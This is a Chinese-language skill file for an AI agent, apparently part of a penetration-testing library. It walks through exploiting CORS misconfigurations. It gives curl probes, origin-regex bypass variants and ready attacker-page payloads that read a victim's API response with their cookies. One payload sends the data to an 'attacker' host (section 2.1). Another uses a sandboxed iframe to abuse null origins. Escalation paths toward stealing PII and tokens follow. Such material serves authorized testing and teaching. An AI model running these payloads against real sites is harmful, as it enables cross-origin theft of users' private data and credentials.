---
name: cors-cross-origin-misconfiguration
description: |
  CORS（跨源资源共享）配置缺陷方法学与决策树。覆盖 ACAO 反射通配及子域正则绕过、
  Allow-Credentials:true 配 *、null origin 接受、正则白名单注入、通配符子域、
  WebSocket/SOP 旁路、Origin 头反射到 Access-Control-Allow-Headers/Methods、
  prefetch 缓存投毒、子域 XSS 放大 CORS。触发场景：目标 API 有 CORS 头（ACAO/ACAC）、
  `Access-Control-Allow-Origin: *` 同时带凭据、ACAO 反射 Origin 头、ACAO 正则匹配子域易注入、
  目标支持 `credentials: include` 跨域 fetch、Origin: null 被接受（sandbox iframe/data URL）、
  找到子域 XSS 想放大打主域 API、CTF CORS lab、单点登录 token 跨域读取时使用。关键词：
  CORS、Access-Control-Allow-Origin、ACAO、Allow-Credentials、Origin reflection、null origin、
  cross-origin fetch、credentials include。
---

# SKILL: CORS Misconfiguration — 跨源配置缺陷

你处理的是"目标 API 的 CORS 响应头配置不严（ACAO 反射/通配+凭据/null 接受/正则注入），让攻击者页面能跨域带 victim Cookie 调目标 API 读取响应"。

**核心原则**：CORS 漏洞成立的**充分条件**是 `Access-Control-Allow-Origin` 反射/接受攻击者域 **且** `Access-Control-Allow-Credentials: true`。两者缺一不可。只 ACAO 反射不带凭据 → 同源策略仍挡 Cookie，价值有限。先确认这两个头同时松。

---

## 0. QUICK START 第一发

```bash
curl -H "Origin: https://evil.example" -i https://target.com/api/me
```
看响应头：
- `Access-Control-Allow-Origin: https://evil.example`（反射我的 Origin）
- `Access-Control-Allow-Credentials: true`

**两行同时成立 = 可被攻击者页面带受害者 Cookie 跨域读 API 响应。**

---

## 1. 缺陷判定决策树

```
ACAO 行为？
├─ 反射 Origin 头原值
│   + ACAC:true → 严重：任意站跨域带 Cookie 读
│   无 ACAC → 只能读不带凭据的公开 API（弱）
├─ 固定 `*`
│   + ACAC:true → 浏览器禁止（* 与 credentials 不兼容，浏览器拒绝）
│   无 ACAC → 公开 API 跨域读（同公开访问，无新增价值）
├─ null（接受 Origin: null）
│   + ACAC:true → 严重：sandbox iframe / data: URL / file: 都产 null origin
│   → 攻击者用 <iframe sandbox> 页发 fetch 即可
├─ 正则白名单匹配
│   → 正则弱可用子域注入：target.com.evil / target.com.evil.com
│   → 或 targetcom 部分匹配
├─ 通配子域（*.target.com）
│   + 找 target 子域 XSS → 用 XSS 页面跨域打主域 API
│   + 子域可注册（GitHub.io 等）→ 注册受白名单子域
└─ 固定合法白名单
    → 严格匹配，这环硬，换其他攻击面
```

## 2. 各缺陷利用

### 2.1 ACAO 反射 + ACAC:true

攻击者页：
```html
<script>
fetch('https://target.com/api/me', {credentials:'include'})
 .then(r=>r.text()).then(t=>fetch('https://attacker/?d='+btoa(t)))
</script>
```
受害者访问攻击者页 → 浏览器带 victim Cookie 调 target API → 响应转给 attacker。

### 2.2 null origin 接受

攻击者用 sandbox iframe（其 origin 为 null）：
```html
<iframe sandbox="allow-scripts allow-forms" srcdoc="
<script>
fetch('https://target.com/api/me',{credentials:'include'})
.then(r=>r.text()).then(t=>parent.postMessage(t,'*'))
</script>
"></iframe>
```
或 `data:text/html,...` 页（也产 null origin）。

### 2.3 正则白名单注入

白名单正则 `^https?://[^/]*\.target\.com` 时：
```
Origin: https://target.com.evil.com      ← .target.com 后跟 .evil.com
Origin: https://evil.target.com.evil.com
Origin: https://target.com.evil
```
逐个测，看 ACAO 是否反射。

常见弱正则：
- `.*target\.com.*` → 任意含 target.com 的 origin 中
- `target\.com$` 但缺 `^` → 拼前缀 `evil.com#target.com`
- 用 `String.endsWith` 判 → 构造 `https://eviltarget.com`

### 2.4 通配子域 + 子域 XSS

`ACAO: *.target.com` + ACAC:true：
1. 找 target 任意子域 XSS（`blog.target.com` 反射）
2. 在 XSS 页 fetch 主域 API（`api.target.com`），ACAO 反射 `blog.target.com` + 带 Cookie
3. 读响应回传 attacker

**子域 XSS 放大**——单独子域 XSS 只能打子域，CORS 通配放大到主域。

### 2.5 可注册子域

`*.target.com` 中若 target 在 GitHub Pages/Heroku 等托管：
- target 配 `ACAO: *.target.github.io`
- attacker 注册 `attacker.target.github.io`
- 用该子域页面打 target API

## 3. WebSocket / SOP 旁路

WebSocket 不强制 CORS（握手后双向），但读不到 HTTP API 响应——是邻接攻击面：
- WS 端点若不校 Origin → 任意页连 WS 偷数据（CSWSH）
- 与 CORS 漏洞互补：CORS 读 HTTP API，CSWSH 打 WS 端点

## 4. preflight 缓存投毒

`Access-Control-Max-Age` 大 + preflight 响应可投毒时：
- 投毒 preflight 让某攻击者域长期被允许 → 持久化跨域读
- 较少见，但高价值目标值得测

## 5. 实测清单

```bash
# 反射测试
curl -H "Origin: https://evil.example" -i https://target/api
# null origin
curl -H "Origin: null" -i https://target/api
# 子域变体
for o in target.com.evil.com evil.target.com target.com.evil; do
  echo "=== $o ==="; curl -H "Origin: https://$o" -i https://target/api | grep -i 'access-control'
done
# 子域通配用
curl -H "Origin: https://blog.target.com" -i https://target/api
```

确认：ACAO 反射我的 Origin **且** ACAC:true → 可利用。

## 6. 升级路径

```
确认 CORS 缺陷
├─ 反射+凭据 → 攻击者页偷 victim API 响应
│   → 含 PII/邮箱/手机/订单 → 信息泄露
├─ null 接受 → sandbox iframe 同样偷
├─ 通配+子域 XSS → 放大到主域敏感 API
├─ 反射 + token 在 header → 配合 CSRF token 跨域读（若 AC-Allow-Headers 反射）
└─ preflight 投毒 → 持久化跨域
```

---

## 必须避免的坑

1. **ACAO 与 ACAC 必须同时松**——浏览器禁止 `ACAO:* + ACAC:true` 组合，但配置成"反射 Origin + ACAC:true"就绕过了这禁令。判定时两个头一起看。
2. **`*` 不等于全开**——`ACAO:*` 无 ACAC 时浏览器不发 Cookie，等同公开访问，非漏洞。别误报。
3. **null origin 来源多样**——sandbox iframe / data URL / file:// / 跨协议跳转都产 null，是真实可用的攻击向量，不是理论。
4. **正则白名单普遍弱**——开发者爱用 `.*target.com.*` / endsWith，逐变体测，常中。
5. **子域 XSS 是 CORS 放大器**——单独 XSS CVE 低，配通配 CORS 升到主域高敏感 API。
6. **preflight 不带 Cookie**——preflight 是 OPTIONS 不带凭据，别测试时只看 preflight 就以为安全；要看实际带凭据请求的响应头。
7. **CSWSH 与 CORS 是两回事**——WebSocket 不走 CORS，单独打。

## Reference 文件使用指南

| 场景 | 读取文件 | 触发条件 |
|---|---|---|
| 历史正则绕过 case + 各框架默认 CORS 配（Spring/CorsFilter/express/ASP） | `references/bypass-cases.md` | 正则白名单要逐变体试 + 判定框架默认 |
| 本地 PAT 语料 CORS | `../payloads-all-the-things/references/CORS Misconfiguration/README.md` | 需要更多 PoC HTML 模板 |

## 与其他 skill 的关系

- CORS 常与 OAuth token 跨域读取串 → `oauth-oidc-misconfiguration`（implicit token 在 fragment，CORS 放大泄露）
- 子域 XSS 放大 → XSS 类（`payloads-all-the-things` XSS Injection）
- 跨域读 API 响应拿凭据/CSRF token → `jwt-oauth-token-attacks`、业务越权
- WebSocket 旁路 → 待补 WS 专项（暂散落 PAT）
- 全方法学路由 → `pentest-playbook`
